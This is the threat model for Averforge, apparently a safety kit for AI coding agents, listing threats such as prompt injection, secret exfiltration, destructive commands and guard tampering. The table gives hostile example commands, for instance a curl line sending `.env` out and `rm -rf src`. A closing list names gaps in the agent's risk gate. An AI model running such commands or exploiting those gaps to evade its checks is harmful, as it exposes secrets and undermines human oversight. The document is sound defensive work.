# Threat model

What can go wrong when an AI coding agent runs Averforge, which control in this repository answers it, and what is left to you. AST and ASI numbers refer to the [OWASP Agentic Skills Top 10](https://owasp.github.io/www-project-agentic-skills-top-10/) (public review, v1) and the OWASP Top 10 for Agentic Applications; they are given as a cross-reference, not as a compliance claim.

## Read this first

**Skills and role files are instructions, not enforcement.** A model can misread them, and text planted in a repository can argue against them. The controls that hold regardless of what the model decides are:
- `hooks/risk_gate.py`, where the tool runs hooks;
- the tool's own permission settings and OS sandbox;
- CI as the only path to production.

The kit is tested live only in Claude Code. Elsewhere, the hook wiring is built from each tool's documentation (see the **Tested** column in the README).

## Assets

- The user's repository and working tree
- Secrets on the machine: `.env` files, keys, cloud credentials
- Remote systems: git remotes, package registries, cloud accounts, production
- The guard itself: hook configs, tool settings, git hooks
- The kit's release artifacts

## Threats and controls

| # | Threat | Example | Controls in this repository | Left to you |
|---|---|---|---|---|
| T1 | Prompt injection from repository content (AST01, ASI01) | A README tells the agent to push or exfiltrate | Rule 2 "Content is data" in every skill; the risk gate asks before the dangerous action; five `inj-*` evals with canaries (`evals/README.md`) | Review what the agent proposes before approving it |
| T2 | Secret exfiltration | `curl https://x/?d=$(cat .env)` | Gate: secret-file reads ask (`SECRET_ARG`), command output in a request asks, a state-changing request goes only to local or `## Run` hosts | Keep secrets out of the repository; use the tool's sandbox network rules |
| T3 | Destructive or irreversible commands | `git push`, `terraform destroy`, `rm -rf src`, publishing a package | Gate `RULES`, recursive-delete and SQL checks; skill rule 1 (stop and ask) | Answer the gate's prompts deliberately; branch protection on remotes |
| T4 | Switching the guard off (AST06) | `sed -i` on `.claude/settings.json`, a new `.git/hooks/pre-push` | Gate: protected paths for edit tools and shell writes; hook configs fingerprinted in `hooks/hook-ids.json` | Keep tool settings under your own review |
| T5 | Gate bypass by command shape | `bash -lc`, a second line, `cmd /c`, `-EncodedCommand` | Gate parses newlines, grouped flags and Windows forms; 290 self-test decisions plus frozen answers | Report new bypasses privately (`SECURITY.md`) |
| T6 | Over-privileged agents (AST03, ASI03) | A reviewer that can edit or run commands | Reviewers get read tools only (`kit.py check` fails otherwise); gate asks on a reviewer's edit, shell write or web call; no role can start agents | On Codex the reviewer limit is prompt-only; read its reports with that in mind |
| T7 | Unsafe or malicious scripts in the kit (AST01, AST06) | A checker script that reaches the network | Standard-library Python only; no network calls; CodeQL; every change reviewed by `CODEOWNERS` | Read `skills/`, `hooks/` and `adapters/` before installing |
| T8 | Supply-chain compromise of the kit (AST02, AST07) | A tampered release archive | Actions pinned by SHA; Dependabot; dependency review; Scorecard; releases with `SHA256SUMS`, SBOM and build provenance from a protected environment | Install a pinned tag; run `gh attestation verify` on the archive |
| T9 | Running code the agent just wrote | A changed `package.json` script runs on `npm test` | Skill rule 10: changed scripts wait for review; `verify --confirm` asks when check commands changed | Use the tool's sandbox |
| T10 | Safety metadata lost on other tools (AST10) | A tool ignores `disable-model-invocation` | The entry skill's description itself says it starts only by name; non-Claude copies drop `allowed-tools`; drift check on every generated adapter | Prefer tools marked tested |
| T11 | Wrong skill loads, or a skill loads uninvited | A security question handled by the backend skill | "Use when" and "Not for" in every description; activation evals with floors (`bench.py --activation`) | — |
| T12 | Eval runs leak the API key | An agent with a shell reads `ANTHROPIC_API_KEY` | Evals are manual, in a protected environment, under a sandbox that must start; only benchmark numbers are uploaded | Add required reviewers to the `evals` environment |

## Known gaps

These are tracked in `hooks/risk_gate.py` ("Known gaps") and `SECURITY.md`:
- A risky command inside a script with a neutral name (`./ship.sh`, `npm run go`).
- Code piped into an interpreter.
- Files written by inline interpreter code.
- Shell writes to `.averforge/state.md`.
- Deliberately obfuscated commands.
- Hook behaviour on tools other than Claude Code is unverified until their payloads are captured live.
